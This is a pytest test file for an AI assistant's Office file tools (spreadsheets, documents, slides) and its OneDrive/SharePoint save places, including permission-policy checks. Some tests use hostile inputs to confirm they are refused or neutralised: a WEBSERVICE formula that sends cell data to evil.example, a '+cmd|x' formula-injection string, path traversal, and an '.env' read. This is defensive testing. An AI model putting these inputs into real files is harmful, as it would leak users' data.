"""1.22.0: make_spreadsheet, make_document, make_slides, the save places and the OneDrive/SharePoint folder finder.
Everything is checked on the bytes of the files (zip, XML parts) and read back with openpyxl, python-docx and python-pptx.
Synced folders use fake registry, environment and folder data: the real profile's OneDrive is never read."""
import io
import json
import re
import zipfile
from pathlib import Path

import pytest

from trigami import office_common, syncfolders
from trigami.executor import Executor
from trigami.office_common import SpecError
from trigami.places import Place, PlaceError, PlaceRegistry, clean_filename, clean_subfolder
from trigami.policy import ALLOW, CONFIRM, DENY, Policy
from trigami.tools import Toolbox

SALES = {
    "title": "Sales",
    "sheets": [{
        "name": "Sales", "header": ["Month", "Revenue", "Cost", "Zip", "Date"],
        "rows": [["Jan", "4,200", 3100, "00123", "2026-01-05"], ["Feb", "$4,350.50", "=B3*0.7", "02134", "3/5/2026"], ["Mar", 5000, 2000, "10001", "March 7, 2026"]],
        "formats": {"Revenue": "currency", "Date": "date"}, "totals": True,
        "charts": [{"type": "column", "title": "Revenue", "x_title": "Month", "y_title": "USD", "values": "B2:B4"},
                   {"type": "pie", "categories": "A2:A4", "values": "B2:B4", "sheet": "Charts"}],
    }],
}


@pytest.fixture
def tb(tmp_path):
    return Toolbox(tmp_path)


def make(tb, tool, spec, path, **extra):
    return tb.specs[tool].func({"spec": spec, "path": path, **extra})


def zread(path_or_bytes, name):
    data = path_or_bytes if isinstance(path_or_bytes, bytes) else Path(path_or_bytes).read_bytes()
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        return z.read(name).decode("utf-8")


# ---- spreadsheet ---------------------------------------------------------------------------------------------
def test_xlsx_structure_formulas_formats_charts(tb, tmp_path):
    out = make(tb, "make_spreadsheet", SALES, "sales.xlsx")
    assert out.startswith("Saved sales.xlsx") and "1 sheet (Sales: 3 rows x 5 columns), 2 charts" in out
    f = tmp_path / "sales.xlsx"
    with zipfile.ZipFile(f) as z:
        assert z.testzip() is None
        names = z.namelist()
        assert sum(n.startswith("xl/charts/chart") for n in names) == 2
        assert "fullCalcOnLoad=\"1\"" in z.read("xl/workbook.xml").decode()  # Excel recalculates every formula when it opens the file
    import openpyxl
    wb = openpyxl.load_workbook(f)
    ws = wb["Sales"]
    assert [c.value for c in ws[1]] == ["Month", "Revenue", "Cost", "Zip", "Date"]
    assert ws["B2"].value == 4200 and ws["B3"].value == 4350.5          # "4,200" and "$4,350.50" became numbers
    assert ws["D2"].value == "00123"                                    # a leading-zero code stays text
    assert ws["C3"].value == "=B3*0.7"
    assert ws["E2"].value.year == 2026 and ws["E3"].value.month == 3 and ws["E4"].value.day == 7  # real dates
    assert ws["B2"].number_format == '"$"#,##0.00' and ws["E2"].number_format == "m/d/yyyy"
    assert ws["A5"].value == "Total" and ws["B5"].value == "=SUM(B2:B4)" and ws["C5"].value == "=SUM(C2:C4)"
    assert ws.freeze_panes == "A2" and ws.auto_filter.ref == "A1:E4"
    assert len(ws._charts) == 1 and len(wb["Charts"]._charts) == 1
    vals = openpyxl.load_workbook(f, data_only=True)["Sales"]
    assert vals["B5"].value == pytest.approx(13550.5)                   # the totals row carries its computed value as well


def test_xlsx_chart_points_at_the_intended_ranges(tb, tmp_path):
    make(tb, "make_spreadsheet", SALES, "sales.xlsx")
    xml = zread(tmp_path / "sales.xlsx", "xl/charts/chart1.xml")
    assert "Sales!$B$2:$B$4" in xml and "Sales!$A$2:$A$4" in xml and "Sales!$B$1" in xml
    assert "Revenue" in xml and "Month" in xml and "USD" in xml            # title and both axis titles


@pytest.mark.parametrize("ctype", ["bar", "column", "line", "pie", "scatter"])
def test_xlsx_every_chart_type(tb, tmp_path, ctype):
    spec = {"sheets": [{"name": "D", "header": ["x", "y"], "rows": [[1, 2], [2, 4], [3, 9]], "charts": [{"type": ctype}]}]}
    assert "1 chart" in make(tb, "make_spreadsheet", spec, f"{ctype}.xlsx")
    assert "xl/charts/chart1.xml" in zipfile.ZipFile(tmp_path / f"{ctype}.xlsx").namelist()


def test_xlsx_properties_and_no_library_name(tb, tmp_path):
    make(tb, "make_spreadsheet", SALES, "sales.xlsx")
    data = (tmp_path / "sales.xlsx").read_bytes()
    assert "<dc:creator>Trigami</dc:creator>" in zread(data, "docProps/core.xml")
    assert "<Company>G3NO SYSTEMS, LLC</Company>" in zread(data, "docProps/app.xml")
    assert office_common.library_names_in(data) == []


@pytest.mark.parametrize("name,why", [
    ("a:b", "does not allow"), ("x" * 32, "31"), ("History", "reserved"), ("'q", "apostrophe"), ("a/b", "does not allow"), ("", "needs a 'name'"),
])
def test_xlsx_bad_sheet_names(tb, name, why):
    out = make(tb, "make_spreadsheet", {"sheets": [{"name": name, "header": ["a"], "rows": []}]}, "x.xlsx")
    assert out.startswith("error:") and why in out and "Traceback" not in out


def test_xlsx_duplicate_sheet_names_without_regard_to_case(tb):
    spec = {"sheets": [{"name": "Data", "header": ["a"]}, {"name": "data", "header": ["a"]}]}
    assert "two sheets are named" in make(tb, "make_spreadsheet", spec, "x.xlsx")


def test_xlsx_formula_with_a_network_function_is_refused(tb, tmp_path):
    spec = {"sheets": [{"name": "A", "header": ["a"], "rows": [['=WEBSERVICE("http://evil.example/"&A1)']]}]}
    out = make(tb, "make_spreadsheet", spec, "x.xlsx")
    assert out.startswith("error:") and "formula" in out and not (tmp_path / "x.xlsx").exists()


def test_xlsx_text_that_looks_like_a_url_or_formula_stays_text(tb, tmp_path):
    spec = {"sheets": [{"name": "A", "header": ["a"], "rows": [["http://example.com"], ["+cmd|x"], ["@SUM(1)"]]}]}
    make(tb, "make_spreadsheet", spec, "x.xlsx")
    import openpyxl
    ws = openpyxl.load_workbook(tmp_path / "x.xlsx")["A"]
    assert [ws[f"A{i}"].value for i in (2, 3, 4)] == ["http://example.com", "+cmd|x", "@SUM(1)"]
    assert "hyperlink" not in zread(tmp_path / "x.xlsx", "xl/worksheets/sheet1.xml").lower()


@pytest.mark.parametrize("bad,why", [
    ({"type": "column", "values": "B2:B99"}, "outside the data"),
    ({"type": "column", "values": "nonsense"}, "not a cell range"),
    ({"type": "donut"}, "not one of"),
    ({"type": "column", "values": "Other!B2:B3"}, "not in this workbook"),
    ({"type": "pie", "values": ["B2:B3", "B2:B3"]}, "one series"),
])
def test_xlsx_bad_charts_say_what_to_fix(tb, bad, why):
    spec = {"sheets": [{"name": "S", "header": ["a", "b"], "rows": [["x", 1], ["y", 2]], "charts": [bad]}]}
    out = make(tb, "make_spreadsheet", spec, "x.xlsx")
    assert out.startswith("error:") and why in out


def test_xlsx_errors_are_plain_not_tracebacks(tb):
    for spec in ("not json", {"sheets": []}, {"sheets": [{"name": "A", "header": ["a"], "rows": [[1, 2]]}]}, {"bogus": 1}, [1],
                 {"sheets": [{"name": "A", "header": ["a"], "rows": ["x"]}]}):
        out = make(tb, "make_spreadsheet", spec, "x.xlsx")
        assert out.startswith("error:") and "Traceback" not in out, out


def test_xlsx_spec_as_json_string_and_non_number_in_currency_column(tb, tmp_path):
    spec = json.dumps({"sheets": [{"name": "A", "header": ["a", "b"], "rows": [["x", "1,000"]], "formats": {"b": "currency"}}]})
    assert make(tb, "make_spreadsheet", spec, "x.xlsx").startswith("Saved")
    bad = {"sheets": [{"name": "A", "header": ["a", "b"], "rows": [["x", "lots"]], "formats": {"b": "currency"}}]}
    assert "not a number" in make(tb, "make_spreadsheet", bad, "y.xlsx")


def test_xlsx_future_functions_are_prefixed(tb, tmp_path):
    spec = {"sheets": [{"name": "A", "header": ["k", "v"], "rows": [["a", 1], ["b", 2], ["=XLOOKUP(\"b\",A2:A3,B2:B3)", None]]}]}
    make(tb, "make_spreadsheet", spec, "x.xlsx")
    assert "_xlfn.XLOOKUP" in zread(tmp_path / "x.xlsx", "xl/worksheets/sheet1.xml")


def test_xlsx_fitted_widths_and_percent(tb, tmp_path):
    spec = {"sheets": [{"name": "A", "header": ["Name", "Share"], "rows": [["A very long name indeed here", "12%"], ["b", 0.5]], "formats": {"Share": "percent"}}]}
    make(tb, "make_spreadsheet", spec, "x.xlsx")
    import openpyxl
    ws = openpyxl.load_workbook(tmp_path / "x.xlsx")["A"]
    assert ws["B2"].value == pytest.approx(0.12) and ws["B3"].value == 0.5 and ws["B2"].number_format == "0.0%"
    assert ws.column_dimensions["A"].width > 20


# ---- document ------------------------------------------------------------------------------------------------
DOC = {"title": "Report", "subtitle": "Q3", "blocks": [
    {"heading": "Summary", "level": 1}, {"paragraph": "Plain **bold** and *italic* words."},
    {"bullets": ["one", "two"]}, {"numbered": ["first", "second"]}, {"numbered": ["again"]},
    {"table": {"header": ["Item", "Cost"], "rows": [["Pens", "$4.00"], ["Ink", "$9.50"]]}},
    {"page_break": True}, {"heading": "Next", "level": 2}]}


def test_docx_readback_properties_and_numbering(tb, tmp_path):
    out = make(tb, "make_document", DOC, "r.docx")
    assert out.startswith("Saved r.docx") and "2 headings" in out and "3 lists" in out and "1 table" in out
    from docx import Document
    d = Document(str(tmp_path / "r.docx"))
    texts = [p.text for p in d.paragraphs]
    assert "Report" in texts and "Plain bold and italic words." in texts
    para = next(p for p in d.paragraphs if p.text.startswith("Plain"))
    assert [(r.text, bool(r.bold), bool(r.italic)) for r in para.runs if r.bold or r.italic] == [("bold", True, False), ("italic", False, True)]
    assert len(d.tables) == 1 and d.tables[0].cell(1, 0).text == "Pens" and d.tables[0].cell(0, 0).paragraphs[0].runs[0].bold
    xml = zread(tmp_path / "r.docx", "word/document.xml")
    assert 'w:type="page"' in xml
    ids = re.findall(r'<w:numId w:val="(\d+)"/>', xml)
    assert len(set(ids)) == 2  # the second numbered list has its own numbering instance, so it starts again at 1
    assert d.core_properties.author == "Trigami" and d.core_properties.last_modified_by == "Trigami"
    data = (tmp_path / "r.docx").read_bytes()
    assert "<Company>G3NO SYSTEMS, LLC</Company>" in zread(data, "docProps/app.xml")
    assert office_common.library_names_in(data) == []


def test_docx_image_and_errors(tb, tmp_path):
    from PIL import Image
    Image.new("RGB", (40, 20), "red").save(tmp_path / "p.png")
    assert "1 image" in make(tb, "make_document", {"blocks": [{"image": "p.png", "width_in": 2}]}, "i.docx")
    assert "was not found" in make(tb, "make_document", {"blocks": [{"image": "nope.png"}]}, "j.docx")
    assert "exactly one of" in make(tb, "make_document", {"blocks": [{"heading": "a", "paragraph": "b"}]}, "k.docx")
    assert "'level' must be 1 to 4" in make(tb, "make_document", {"blocks": [{"heading": "a", "level": 9}]}, "k.docx")
    out = make(tb, "make_document", {"blocks": [{"image": "../outside.png"}]}, "k.docx")
    assert out.startswith("error:")


# ---- slides --------------------------------------------------------------------------------------------------
DECK = {"title": "Deck", "slides": [
    {"type": "title", "title": "Q3 Review", "subtitle": "Finance"},
    {"type": "bullets", "title": "Highlights", "bullets": ["Sales up", "Costs flat"], "notes": "say hi"},
    {"type": "table", "title": "Numbers", "header": ["Month", "Revenue"], "rows": [["Jan", "4,200"]]},
    {"type": "chart", "title": "Revenue", "chart": {"type": "column", "categories": ["Jan", "Feb"], "series": [{"name": "Rev", "values": [4200, "4,350"]}], "y_title": "USD"}},
    {"type": "chart", "title": "Share", "chart": {"type": "pie", "categories": ["a", "b"], "series": [{"name": "s", "values": [1, 2]}]}},
    {"type": "chart", "title": "XY", "chart": {"type": "scatter", "series": [{"name": "s", "values": [[1, 2], [2, 3]]}]}},
    {"type": "image", "title": "Photo", "image": "p.png"}]}


def test_pptx_readback_16_9_charts_properties(tb, tmp_path):
    from PIL import Image
    Image.new("RGB", (80, 40), "blue").save(tmp_path / "p.png")
    out = make(tb, "make_slides", DECK, "d.pptx")
    assert out.startswith("Saved d.pptx") and "7 slides (3 charts, 1 table, 1 image)" in out
    from pptx import Presentation
    p = Presentation(str(tmp_path / "d.pptx"))
    assert p.slide_width * 9 == p.slide_height * 16
    assert len(p.slides) == 7
    charts = [sh for s in p.slides for sh in s.shapes if sh.has_chart]
    assert len(charts) == 3 and list(charts[0].chart.plots[0].categories) == ["Jan", "Feb"]
    assert list(charts[0].chart.plots[0].series[0].values) == [4200, 4350]
    assert p.slides[1].notes_slide.notes_text_frame.text == "say hi"
    assert p.core_properties.author == "Trigami" and p.core_properties.title == "Deck"
    data = (tmp_path / "d.pptx").read_bytes()
    assert "<Company>G3NO SYSTEMS, LLC</Company>" in zread(data, "docProps/app.xml")
    assert office_common.library_names_in(data) == []
    assert sum(n.startswith("ppt/charts/chart") and n.endswith(".xml") for n in zipfile.ZipFile(io.BytesIO(data)).namelist()) == 3


def test_pptx_errors(tb):
    assert "type 'zzz'" in make(tb, "make_slides", {"slides": [{"type": "zzz"}]}, "a.pptx")
    assert "'bullets' list" in make(tb, "make_slides", {"slides": [{"type": "bullets", "title": "t"}]}, "a.pptx")
    bad = {"slides": [{"type": "chart", "title": "t", "chart": {"type": "column", "categories": ["a"], "series": [{"name": "s", "values": [1, 2]}]}}]}
    assert "2 values but there are 1 categories" in make(tb, "make_slides", bad, "a.pptx")
    assert "is not a number" in make(tb, "make_slides", {"slides": [{"type": "chart", "title": "t", "chart": {"type": "line", "categories": ["a"], "series": [{"values": ["x"]}]}}]}, "a.pptx")


# ---- the tools as tools: paths, bookkeeping, policy -----------------------------------------------------------
def test_wrong_extension_and_outside_path(tb, tmp_path):
    assert "must end in .xlsx" in make(tb, "make_spreadsheet", SALES, "sales.docx")
    out = make(tb, "make_spreadsheet", SALES, "../escape.xlsx")
    assert out.startswith("error:") and not (tmp_path.parent / "escape.xlsx").exists()


def test_the_made_file_counts_as_made_by_this_run(tb, tmp_path):
    make(tb, "make_spreadsheet", SALES, "sales.xlsx")
    assert tb.made_by_write_file(tmp_path / "sales.xlsx")      # view_document will not ask the Office approval card for it
    assert tb.created_by_this_run({"path": "sales.xlsx"})


def test_a_locked_file_is_never_overwritten(tb, tmp_path, monkeypatch):
    make(tb, "make_spreadsheet", SALES, "sales.xlsx")
    (tmp_path / "sales.xlsx").write_bytes(b"open in Excel")
    tb._created.clear()
    tb._seen[tb._seen_key(tmp_path / "sales.xlsx")] = tb._file_hash(tmp_path / "sales.xlsx")   # the assistant has read it
    def locked(target, data):
        raise PermissionError("in use")
    monkeypatch.setattr(tb, "_write_atomic", locked)
    out = make(tb, "make_spreadsheet", SALES, "sales.xlsx")
    assert "open or locked" in out and "sales (2).xlsx" in out
    assert (tmp_path / "sales.xlsx").read_bytes() == b"open in Excel" and (tmp_path / "sales (2).xlsx").exists()


def test_tool_arguments_are_validated(tb):
    from trigami.tools import validate_args
    spec = tb.specs["make_spreadsheet"]
    assert validate_args(spec, {"spec": {}, "path": "a.xlsx"}) == ""
    assert validate_args(spec, {"spec": "{}", "path": "a.xlsx"}) == ""
    assert "unexpected" in validate_args(spec, {"spec": {}, "path": "a.xlsx", "x": 1})
    assert "path" in validate_args(spec, {"spec": {}})
    for n in ("make_spreadsheet", "make_document", "make_slides"):
        assert "not your own code" in tb.specs[n].description


def _policy(tb, tmp_path):
    pol = Policy(tmp_path)
    Executor(pol, tb)  # wires the places and the shared-library approvals
    return pol


def test_policy_judges_a_project_path_as_write_file(tb, tmp_path):
    pol = _policy(tb, tmp_path)
    assert pol.check("make_spreadsheet", {"spec": {}, "path": "out/a.xlsx"}).verdict == ALLOW
    assert pol.check("make_spreadsheet", {"spec": {}, "path": ".vscode/a.xlsx"}).verdict == CONFIRM       # hidden tool-config path
    assert pol.check("make_spreadsheet", {"spec": {}, "path": "../a.xlsx"}).verdict == DENY
    (tmp_path / "a.xlsx").write_bytes(b"x")
    assert pol.check("make_spreadsheet", {"spec": {}, "path": "a.xlsx"}).rule == "file.overwrite"
    assert pol.check("make_spreadsheet", {"spec": {}, "path": "a.xlsx", "bogus": 1}).verdict == DENY
    assert pol.check("make_spreadsheet", {"spec": {}, "path": "a.xlsx", "place": "Nowhere"}).rule == "office.unknown_place"


def _fake_places(tmp_path):
    mine, team = tmp_path / "OneDrive - Acme", tmp_path / "Finance - Documents"
    mine.mkdir(), team.mkdir()
    return mine, team, [Place("OneDrive - Acme", "onedrive", "local", str(mine)), Place("SharePoint: Finance - Documents", "sharepoint", "local", str(team), True)]


def test_policy_asks_once_per_shared_library_and_never_for_personal(tb, tmp_path):
    work = tmp_path / "w"
    work.mkdir()
    tb2 = Toolbox(work)
    _mine, team, places = _fake_places(tmp_path)
    tb2.office.places.add_provider(lambda: places)
    pol = _policy(tb2, work)
    a = {"spec": {"sheets": [{"name": "S", "header": ["a"], "rows": [[1]]}]}, "path": "Budget.xlsx"}
    assert pol.check("make_spreadsheet", {**a, "place": "OneDrive - Acme"}).verdict == ALLOW
    d = pol.check("make_spreadsheet", {**a, "place": "SharePoint: Finance - Documents"})
    assert d.verdict == CONFIRM and d.locked and d.rule == "office.shared" and "everyone with access" in d.reason
    out = tb2.specs["make_spreadsheet"].func({**a, "place": "SharePoint: Finance - Documents"})   # the person said yes, so the tool ran
    assert "Saved" in out and "shared" in out and (team / "Budget.xlsx").exists()
    assert pol.check("make_spreadsheet", {**a, "place": "SharePoint: Finance - Documents"}).verdict == ALLOW   # not asked again this session


# ---- places and synced folders --------------------------------------------------------------------------------
def test_registry_resolves_and_lists(tmp_path):
    reg = PlaceRegistry()
    reg.add_provider(lambda: [Place("A", "local", root=str(tmp_path))])
    reg.add_provider(lambda: (_ for _ in ()).throw(RuntimeError("broken provider")))
    reg.add_writer("local", syncfolders.LocalWriter)
    assert [p.name for p in reg.list_places()] == ["A"] and reg.resolve(" a ").name == "A" and reg.resolve("zzz") is None
    with pytest.raises(PlaceError, match="Known places: A"):
        reg.save("zzz", "x.xlsx", b"x")
    assert reg.save("A", "x.xlsx", b"x", "sub/dir").where.endswith("x.xlsx")
    with pytest.raises(PlaceError):
        reg.save("A", "x.xlsx", b"x", "../up")
    with pytest.raises(PlaceError, match="not available"):
        PlaceRegistry().writer_for(Place("B", "graph", backend="graph"))
    assert clean_filename("a/b\\c:d.xlsx") == "c_d.xlsx" and clean_subfolder("a\\b//c") == "a/b/c"


def test_local_writer_never_replaces(tmp_path):
    w = syncfolders.LocalWriter(Place("A", "onedrive", root=str(tmp_path)))
    r1 = w.save("Budget.xlsx", b"1")
    r2 = w.save("Budget.xlsx", b"2")
    r3 = w.save("Budget.xlsx", b"3")
    assert (r1.final_name, r2.final_name, r3.final_name) == ("Budget.xlsx", "Budget (2).xlsx", "Budget (3).xlsx")
    assert "already there" in r2.notes[0] and (tmp_path / "Budget.xlsx").read_bytes() == b"1"
    assert not [p for p in tmp_path.iterdir() if "trigami-tmp" in p.name]


FAKE_REG = [
    {"MountPoint": "{p}/OneDrive - Acme", "UrlNamespace": "https://acme-my.sharepoint.com/personal/sam_acme_com/Documents/", "LibraryType": "mysite"},
    {"MountPoint": "{p}/OneDrive - Acme", "UrlNamespace": "https://acme-my.sharepoint.com/personal/sam_acme_com/Documents/", "LibraryType": "personal"},
    {"MountPoint": "{p}/Finance - Documents", "UrlNamespace": "https://acme.sharepoint.com/sites/Finance/Shared Documents/", "LibraryType": "teamsite"},
    {"MountPoint": "{p}/Gone - Documents", "LibraryType": "teamsite"},
    {"UrlNamespace": "x"},
]


def test_synced_places_from_registry_and_environment(tmp_path):
    (tmp_path / "OneDrive - Acme").mkdir()
    (tmp_path / "Finance - Documents").mkdir()
    (tmp_path / "OneDrive").mkdir()
    reg = [{k: v.replace("{p}", str(tmp_path)) for k, v in row.items()} for row in FAKE_REG]
    places = syncfolders.synced_places(env={"OneDriveConsumer": str(tmp_path / "OneDrive")}, registry=lambda: reg, platform="win32")
    got = {p.name: (p.kind, p.shared) for p in places}
    assert got == {"OneDrive - Acme": ("onedrive", False), "SharePoint: Finance - Documents": ("sharepoint", True), "OneDrive": ("onedrive", False)}
    assert "(shared with a team)" in syncfolders.places_text(places)


def test_synced_places_work_when_none_exist(tmp_path):
    assert syncfolders.synced_places(env={}, registry=lambda: [], platform="win32") == []
    assert syncfolders.synced_places(env={"OneDrive": str(tmp_path / "missing")}, registry=lambda: [], platform="win32") == []
    assert syncfolders.synced_places(env={}, registry=lambda: (_ for _ in ()).throw(OSError("x")), platform="win32") == []
    assert syncfolders.synced_places(home=tmp_path, platform="darwin") == []
    assert "none found" in syncfolders.places_text([])


def test_synced_places_on_a_mac(tmp_path):
    cs = tmp_path / "Library" / "CloudStorage"
    (cs / "OneDrive-Personal").mkdir(parents=True)
    (cs / "OneDrive-Acme").mkdir()
    (cs / "OneDrive-SharedLibraries-Acme" / "Finance - Documents").mkdir(parents=True)
    (cs / "Dropbox").mkdir()
    got = {p.name: (p.kind, p.shared) for p in syncfolders.synced_places(home=tmp_path, platform="darwin")}
    assert got == {"OneDrive": ("onedrive", False), "OneDrive - Acme": ("onedrive", False), "SharePoint: Finance - Documents": ("sharepoint", True)}


def test_the_real_registry_reader_never_raises():
    assert isinstance(syncfolders.read_registry(), list)  # the autouse fixture returns [] in tests; the call shape is what matters


def test_hydrate_waits_and_reports_clearly(tmp_path):
    f = tmp_path / "pic.png"
    f.write_bytes(b"x")
    syncfolders.hydrate(f, placeholder=lambda p: False)                                  # already here: no wait
    state = {"left": True}
    def touch(p):
        state["left"] = False
    syncfolders.hydrate(f, 2, placeholder=lambda p: state["left"], touch=touch)           # downloads, then reads as local
    with pytest.raises(PlaceError, match="stored only online in OneDrive"):
        syncfolders.hydrate(f, 0.2, placeholder=lambda p: True, touch=lambda p: None)
    assert syncfolders.is_placeholder(f) is False


def test_new_files_do_not_need_hydration(tmp_path, monkeypatch):
    called = []
    monkeypatch.setattr(syncfolders, "hydrate", lambda *a, **k: called.append(a))
    syncfolders.LocalWriter(Place("A", "onedrive", root=str(tmp_path))).save("a.xlsx", b"x")
    assert called == []


def test_a_save_to_microsoft_365_asks_like_a_graph_write(tb, tmp_path):
    from dataclasses import replace
    tb.office.places.add_provider(lambda: [Place("Microsoft 365: OneDrive Docs", "graph", "graph", shared=True, ref="d|f")])
    pol = _policy(tb, tmp_path)
    a = {"spec": {}, "path": "Budget.xlsx", "place": "Microsoft 365: OneDrive Docs"}
    d = pol.check("make_spreadsheet", a)
    assert d.verdict == CONFIRM and d.rule == "graph.write" and "Microsoft 365" in d.reason
    pol.ext_read_hosts = {"example.com"}                                    # the assistant read a page in the person's own browser
    d2 = pol.check("make_spreadsheet", a)
    assert d2.verdict == CONFIRM and "Microsoft 365" in d2.reason and d2.rule != "graph.write"
    bh = Policy(tmp_path, settings=replace(pol.settings, braveheart=True))
    bh.office_place = pol.office_place
    bh.ext_read_hosts = {"example.com"}
    assert bh.check("make_spreadsheet", a).verdict == CONFIRM               # Braveheart does not skip the after-a-browser-read ask


# ---- review fixes ---------------------------------------------------------------------------------------------------
def test_ids_phone_numbers_and_percent_columns_are_handled_safely(tb, tmp_path):
    spec = {"sheets": [{"name": "A", "header": ["Year", "Rate", "Phone", "Card", "Amt"],
                        "rows": [[2023, "10%", "+15551234567", "4111111111111111", 5], [2024, "20%", "1E5", "4111111111111112", 7]], "totals": True}]}
    make(tb, "make_spreadsheet", spec, "x.xlsx")
    import openpyxl
    ws = openpyxl.load_workbook(tmp_path / "x.xlsx")["A"]
    assert ws["C2"].value == "+15551234567" and ws["C3"].value == "1E5" and ws["D2"].value == "4111111111111111"
    assert ws["B2"].value == pytest.approx(0.1) and ws["B2"].number_format == "0.0%"
    assert ws["A4"].value == "Total" and ws["E4"].value == "=SUM(E2:E3)"
    assert ws["B4"].value is None and ws["C4"].value is None            # a percent column, a phone column and a year are not added up
    spec["sheets"][0]["totals"] = {"Rate": "average"}
    make(tb, "make_spreadsheet", spec, "y.xlsx")
    assert openpyxl.load_workbook(tmp_path / "y.xlsx", data_only=True)["A"]["B4"].value == pytest.approx(0.15)
    assert "first column" in make(tb, "make_spreadsheet", {**spec, "sheets": [{**spec["sheets"][0], "totals": {"Year": "sum"}}]}, "z.xlsx")


def test_an_existing_file_that_was_not_read_is_not_replaced(tb, tmp_path):
    (tmp_path / "Budget.xlsx").write_bytes(b"precious")
    out = make(tb, "make_spreadsheet", SALES, "Budget.xlsx")
    assert "read Budget.xlsx first" in out and (tmp_path / "Budget.xlsx").read_bytes() == b"precious"
    make(tb, "make_spreadsheet", SALES, "new.xlsx")
    assert "Saved" in make(tb, "make_spreadsheet", SALES, "new.xlsx")      # the assistant's own file may be remade


def test_reserved_windows_names_and_stray_asterisks(tb, tmp_path):
    with pytest.raises(PlaceError, match="reserved"):
        clean_filename("NUL.xlsx")
    with pytest.raises(PlaceError, match="reserved"):
        clean_subfolder("ok/CON")
    make(tb, "make_document", {"blocks": [{"paragraph": "2*3*4 and *real*"}, {"bullets": ["a", None]}]}, "s.docx")
    from docx import Document
    d = Document(str(tmp_path / "s.docx"))
    para = next(p for p in d.paragraphs if p.text.startswith("2*3*4"))
    assert para.text == "2*3*4 and real" and [r.text for r in para.runs if r.italic] == ["real"]
    assert [p.text for p in d.paragraphs if p.style.name == "List Bullet"] == ["a"]


def test_a_picture_in_a_spec_is_judged_like_read_file(tb, tmp_path):
    pol = _policy(tb, tmp_path)
    ok = {"spec": {"blocks": [{"image": "p.png"}]}, "path": "a.docx"}
    assert pol.check("make_document", ok).verdict == ALLOW
    assert pol.check("make_document", {**ok, "spec": json.dumps({"blocks": [{"image": "../../outside.png"}]})}).verdict == DENY
    assert pol.check("make_slides", {"spec": {"slides": [{"type": "image", "image": ".env"}]}, "path": "a.pptx"}).verdict == CONFIRM


def test_a_save_into_a_shared_synced_library_after_a_browser_read_asks_again(tb, tmp_path):
    work = tmp_path / "w"
    work.mkdir()
    tb2 = Toolbox(work)
    _mine, team, places = _fake_places(tmp_path)
    tb2.office.places.add_provider(lambda: places)
    pol = _policy(tb2, work)
    tb2.office.shared_ok.add("sharepoint: finance - documents")             # approved earlier this session
    a = {"spec": {}, "path": "x.xlsx", "place": "SharePoint: Finance - Documents"}
    assert pol.check("make_spreadsheet", a).verdict == ALLOW
    pol.ext_read_hosts = {"example.com"}
    assert pol.check("make_spreadsheet", a).verdict == CONFIRM


def test_a_microsoft_365_save_is_not_waived_by_the_auto_allow_list(tb, tmp_path):
    from dataclasses import replace
    tb.office.places.add_provider(lambda: [Place("Microsoft 365: OneDrive Docs", "graph", "graph", shared=True, ref="d|f")])
    pol = _policy(tb, tmp_path)
    pol.settings = replace(pol.settings, auto_allow=frozenset({"make_spreadsheet"}))
    a = {"spec": {}, "path": "Budget.xlsx", "place": "Microsoft 365: OneDrive Docs"}
    d = pol.check("make_spreadsheet", a)
    assert d.verdict == CONFIRM and d.locked
    pol.settings = replace(pol.settings, profile="trusted-machine")
    assert pol.check("make_spreadsheet", a).verdict == ALLOW                 # only the trusted-machine profile waives it, like a Graph write
